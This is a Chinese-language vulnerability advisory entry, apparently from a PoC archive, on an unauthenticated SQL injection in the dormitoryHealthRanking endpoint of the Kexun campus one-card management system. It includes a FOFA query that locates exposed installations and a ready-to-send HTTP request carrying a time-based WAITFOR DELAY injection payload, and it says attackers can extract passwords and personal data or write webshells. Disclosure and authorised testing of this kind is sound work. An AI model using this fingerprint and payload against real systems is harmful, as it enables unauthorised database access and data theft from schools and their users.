---
title: 科讯一卡通管理系统dormitoryHealthRanking存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 科讯一卡通管理系统
published: '2024-07-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7590.html
biupoc_url: https://poc.biu.life/ti/7BKGNHnI_SWnmw3XI5wtGCmolTUFjpJv2VqwMp7UPi--0afjLPVsQPw60YJkn1S0PAD06zOxCu15GoDCegSGdXLqi4tpmiHOcO5mhnyAA4cT02f0bUPoyswjK-73B3Mw-Q
references:
- https://www.ddpoc.com/DVB-2024-7590.html
---

# 科讯一卡通管理系统dormitoryHealthRanking存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7BKGNHnI_SWnmw3XI5wtGCmolTUFjpJv2VqwMp7UPi--0afjLPVsQPw60YJkn1S0PAD06zOxCu15GoDCegSGdXLqi4tpmiHOcO5mhnyAA4cT02f0bUPoyswjK-73B3Mw-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：科讯一卡通管理系统
- **收录日期**：2024-07-22
- **PoC 状态**：Public

## 描述

科讯一卡通管理系统是一套集多种功能于一体的综合性管理系统。科讯图书馆综合管理云平台dormitoryHealthRanking存在SQL注入，未经身份验证的远程攻击者除了可以利用SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
# 科讯一卡通管理系统dormitoryHealthRanking存在SQL注入漏洞



科讯校园一卡通管理系统dormitoryHealthRanking存在SQL注入漏洞，未经身份验证的远程攻击者可以利用SQL注入漏洞获取数据库中的信息。



## fofa



```yaml

body="http://www.ahkxsoft.com/" && body="一卡通登录"

```



## poc



```yaml

GET /api/dormitoryHealthRanking?building=1%27%3BWAITFOR+DELAY+%270%3A0%3A5%27-- HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```
```

独立文件：[`pocs/2024/2024_科讯一卡通管理系统dormitoryhealthranking存在sql注入漏洞.http`](../../pocs/2024/2024_科讯一卡通管理系统dormitoryhealthranking存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7590.html
